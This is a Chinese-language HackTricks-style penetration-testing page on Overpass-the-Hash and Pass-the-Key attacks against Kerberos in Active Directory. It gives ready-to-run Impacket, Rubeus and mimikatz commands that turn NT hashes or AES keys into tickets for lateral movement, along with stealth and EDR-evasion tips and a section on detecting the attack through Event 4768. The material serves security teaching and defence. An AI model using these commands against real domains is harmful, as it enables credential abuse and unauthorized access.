# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>关于哈希传递/密钥传递

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>哈希传递/密钥传递（PTK）

**Overpass The Hash/Pass The Key (PTK)** 攻击适用于传统 NTLM 协议受到限制、Kerberos 身份验证占主导地位的环境。此攻击利用用户的 NTLM 哈希或 AES 密钥来请求 Kerberos 票据，从而未经授权访问网络中的资源。

严格来说：

- **Over-Pass-the-Hash** 通常指通过 **NT 哈希**，利用 **RC4-HMAC** Kerberos 密钥将其转换为 Kerberos TGT。
- **Pass-the-Key** 是更通用的方式：在已持有 Kerberos 密钥（例如 **AES128/AES256**）的情况下，直接使用该密钥请求 TGT。

这种区别在强化安全的环境中很重要：如果**已禁用 RC4**，或者 KDC 不再默认使用 RC4，那么**仅有 NT 哈希是不够的**，还需要 **AES 密钥**（或明文密码，以便派生出 AES 密钥）。

要执行此攻击，首先需要获取目标用户帐户的 NTLM 哈希或密码。获得这些信息后，即可为该帐户获取票据授予票据（TGT），从而访问该用户有权限使用的服务或计算机。

可使用以下命令启动此流程：<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

如果需要使用 AES256，可使用 `-aesKey [AES key]` 选项：<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` 还支持通过 `-service <SPN>` **直接使用 AS-REQ 请求服务票据**。如果需要获取特定 SPN 的票据，而不想额外发送 TGS-REQ，这会很有用：

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

此外，获取到的票据还可配合多种工具使用，包括 `smbexec.py` 或 `wmiexec.py`，从而扩大攻击范围。

遇到 _PyAsn1Error_ 或 _KDC 找不到该名称_ 等问题时，通常可以通过更新 Impacket 库或改用主机名而非 IP 地址来解决，从而确保与 Kerberos KDC 兼容。

以下是使用 Rubeus.exe 的另一组命令，展示了此技术的另一种应用方式：<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

此方法与 **Pass the Key** 的做法类似，重点是劫持并直接使用票据进行身份验证。实际操作中：

- `Rubeus asktgt` 会自行发送**原始 Kerberos AS-REQ/AS-REP**，除非要使用 `/luid` 针对其他登录会话，或通过 `/createnetonly` 创建独立会话，否则**无需**管理员权限。<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` 会将凭据材料注入登录会话，因此会**访问 LSASS**，通常需要本地管理员或 `SYSTEM` 权限，而且从 EDR 的角度来看更容易引起注意。

Mimikatz 示例：

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

为符合操作安全要求并使用 AES256，可执行以下命令：

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` 之所以重要，是因为 Rubeus 生成的流量与 Windows 原生 Kerberos 流量略有不同。另请注意，`/opsec` 适用于 **AES256** 流量；与 RC4 搭配使用通常需要 `/force`，这会使其大部分意义荡然无存，因为**在现代域中使用 RC4 本身就是一个明显的信号**。

## <span class="translation-source-anchor" id="detection-notes"></span>检测说明

每次 TGT 请求都会在域控制器上生成 **事件 `4768`**。在当前 Windows 版本中，该事件包含的信息比旧版资料中提到的更多：

- `TicketEncryptionType` 会显示签发 TGT 时使用的加密类型。典型值为 `0x17`（**RC4-HMAC**）、`0x11`（**AES128**）和 `0x12`（**AES256**）。<sup>[[3]](#references)</sup>
- 更新后的事件还会显示 `SessionKeyEncryptionType`、`PreAuthEncryptionType` 以及客户端通告的加密类型，这有助于区分**确实依赖 RC4**的情况与容易造成混淆的旧版默认设置。
- 在现代环境中看到 `0x17`，是一个很好的线索，表明该账户、主机或 KDC 回退路径仍允许使用 RC4，因此更适合基于 NT 哈希的 Over-Pass-the-Hash。

自 2022 年 11 月 Kerberos 加固更新以来，Microsoft 一直在逐步减少默认使用 RC4 的行为；目前公布的指导意见是，**在 2026 年第二季度末之前，将 RC4 从 AD DC 的默认假定加密类型中移除**。从攻击者的角度来看，这意味着**使用 AES 的 Pass-the-Key**正日益成为可靠的途径，而传统的**仅使用 NT 哈希的 OpTH**在经过加固的环境中将越来越容易失败。<sup>[[3]](#references)</sup>

有关 Kerberos 加密类型和相关票据行为的更多详情，请参阅：

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>更隐蔽的版本

> [!WARNING]
> 每个登录会话同一时间只能有一个活动 TGT，因此请务必谨慎。

1. 使用 Cobalt Strike 的 **`make_token`** 创建新的登录会话。
2. 然后，使用 Rubeus 为新的登录会话生成 TGT，而不影响现有会话。

也可以直接在 Rubeus 中通过一个临时的**登录类型 9**会话实现类似的隔离：

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

这样可以避免覆盖当前会话的 TGT，通常也比将票据导入现有登录会话更安全。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Tarlogic - Kerberos (II)：如何攻击 Kerberos？](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus（GitHub 仓库）](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - 检测并修复 Kerberos 中的 RC4 使用情况](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

